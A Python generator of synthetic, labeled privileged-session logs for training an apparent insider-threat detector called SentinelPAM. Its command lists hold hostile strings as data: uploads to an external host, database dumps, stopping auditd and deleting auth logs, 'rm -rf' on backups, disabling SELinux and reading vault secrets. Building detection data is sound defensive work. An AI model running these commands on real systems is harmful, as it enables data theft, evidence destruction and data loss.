"""
Synthetic privileged-session data generator for SentinelPAM.

Simulates admin/DBA/vendor identities each with a stable behavioral baseline
(usual hours, hosts, geo, command vocabulary), then generates sessions that
are either normal (drawn from the identity's own baseline) or anomalous
(one of several insider-threat/compromise patterns). Every session is
labeled, so the detection engine can be trained and evaluated -- and so the
demo can show precision/recall numbers, not just vibes.
"""
import json
import random
from dataclasses import dataclass, field, asdict
from datetime import datetime, timedelta

random.seed(7)

# --- command vocabulary, bucketed by risk class -----------------------------
COMMAND_BUCKETS = {
    "read_only":   ["ls -la", "cat /var/log/app.log", "select * from accounts limit 10",
                     "show tables", "df -h", "ps aux", "systemctl status nginx"],
    "config":      ["vim /etc/nginx/nginx.conf", "chmod 644 config.yml",
                     "systemctl restart api", "useradd svc_report"],
    "data_move":   ["scp report.csv vendor@ext:/tmp/", "mysqldump prod > dump.sql",
                     "curl -T backup.tar.gz https://ext-storage/upload", "aws s3 cp dump.sql s3://ext-bucket/"],
    "priv_esc":    ["sudo su -", "setenforce 0", "grant all privileges on *.* to 'tmp'@'%'",
                     "usermod -aG sudo svc_report"],
    "destructive": ["drop table audit_log", "rm -rf /var/backups/*", "truncate table transactions"],
    "log_tamper":  ["systemctl stop auditd", "rm /var/log/auth.log", "history -c",
                     "auditctl -e 0"],
    "vault_access": ["vault read secret/prod/db-creds", "vault read secret/prod/api-keys"],
}

IDENTITIES = [
    {"id": "dba_amit",     "role": "DBA",      "hosts": ["db-prod-01", "db-prod-02"], "geo": "IN-Pune",   "hours": (9, 19)},
    {"id": "admin_priya",  "role": "SysAdmin", "hosts": ["web-prod-01", "web-prod-02", "bastion-01"], "geo": "IN-Mumbai", "hours": (9, 18)},
    {"id": "vendor_raj",   "role": "Vendor",   "hosts": ["reporting-01"], "geo": "IN-Bengaluru", "hours": (10, 17)},
    {"id": "admin_sara",   "role": "SysAdmin", "hosts": ["web-prod-01", "bastion-01"], "geo": "IN-Delhi", "hours": (8, 20)},
]

ANOMALY_TYPES = [
    "off_hours_access", "new_geo_new_host", "privilege_escalation_chain",
    "mass_data_export", "log_tampering", "credential_dumping",
]


def _pick_commands(buckets, n):
    pool = []
    for b in buckets:
        pool.extend(COMMAND_BUCKETS[b])
    return [random.choice(pool) for _ in range(n)]


def _normal_session(identity, session_id, base_time):
    hour = random.randint(identity["hours"][0], identity["hours"][1] - 1)
    start = base_time.replace(hour=hour, minute=random.randint(0, 59))
    host = random.choice(identity["hosts"])
    n_cmds = random.randint(4, 12)
    buckets = ["read_only"] * 6 + ["config"] * 2  # mostly read-only, occasional config
    commands = _pick_commands(buckets, n_cmds)
    events = []
    t = start
    for c in commands:
        t += timedelta(seconds=random.randint(20, 240))
        events.append({"ts": t.isoformat(), "cmd": c})
    return {
        "session_id": session_id, "identity": identity["id"], "role": identity["role"],
        "host": host, "geo": identity["geo"], "start_time": start.isoformat(),
        "events": events, "label": "normal", "anomaly_type": None,
    }


def _anomalous_session(identity, session_id, base_time, anomaly_type):
    host = random.choice(identity["hosts"])
    geo = identity["geo"]
    hour = random.randint(identity["hours"][0], identity["hours"][1] - 1)

    if anomaly_type == "off_hours_access":
        hour = random.choice([1, 2, 3, 4])
        buckets = ["read_only", "config"]
        n_cmds = random.randint(5, 10)

    elif anomaly_type == "new_geo_new_host":
        geo = random.choice(["RU-Moscow", "NG-Lagos", "KP-Pyongyang", "BR-SaoPaulo"])
        host = "unknown-host-" + str(random.randint(100, 999))
        buckets = ["read_only", "vault_access"]
        n_cmds = random.randint(3, 8)

    elif anomaly_type == "privilege_escalation_chain":
        buckets = None
        n_cmds = None

    elif anomaly_type == "mass_data_export":
        buckets = ["data_move"] * 5 + ["read_only"]
        n_cmds = random.randint(8, 15)

    elif anomaly_type == "log_tampering":
        buckets = ["log_tamper"] * 3 + ["destructive"]
        n_cmds = random.randint(4, 8)

    elif anomaly_type == "credential_dumping":
        buckets = ["vault_access"] * 4 + ["data_move"] * 2
        n_cmds = random.randint(5, 9)

    start = base_time.replace(hour=hour, minute=random.randint(0, 59))
    events = []
    t = start

    if anomaly_type == "privilege_escalation_chain":
        # recon -> escalate -> config/destructive change, in a tight sequence.
        # this is the "intent" pattern the bigram/sequence model is meant to catch --
        # each individual command may look mundane, the *sequence* is the tell.
        seq = (_pick_commands(["read_only"], 2)
               + _pick_commands(["priv_esc"], 2)
               + _pick_commands(["config", "destructive"], 2))
        for c in seq:
            t += timedelta(seconds=random.randint(10, 60))  # fast, unlike normal browsing pace
            events.append({"ts": t.isoformat(), "cmd": c})
    else:
        for c in _pick_commands(buckets, n_cmds):
            t += timedelta(seconds=random.randint(10, 90))
            events.append({"ts": t.isoformat(), "cmd": c})

    return {
        "session_id": session_id, "identity": identity["id"], "role": identity["role"],
        "host": host, "geo": geo, "start_time": start.isoformat(),
        "events": events, "label": "anomalous", "anomaly_type": anomaly_type,
    }


def generate_dataset(n_normal=300, n_anomalous=60, start_date="2026-06-01"):
    base = datetime.fromisoformat(start_date)
    sessions = []
    sid = 0
    for _ in range(n_normal):
        identity = random.choice(IDENTITIES)
        day_offset = random.randint(0, 40)
        sessions.append(_normal_session(identity, f"s{sid}", base + timedelta(days=day_offset)))
        sid += 1
    for _ in range(n_anomalous):
        identity = random.choice(IDENTITIES)
        day_offset = random.randint(0, 40)
        anomaly_type = random.choice(ANOMALY_TYPES)
        sessions.append(_anomalous_session(identity, f"s{sid}", base + timedelta(days=day_offset), anomaly_type))
        sid += 1
    random.shuffle(sessions)
    return sessions


if __name__ == "__main__":
    data = generate_dataset()
    with open("data/sessions.json", "w") as f:
        json.dump(data, f, indent=2)
    print(f"Generated {len(data)} sessions -> data/sessions.json")
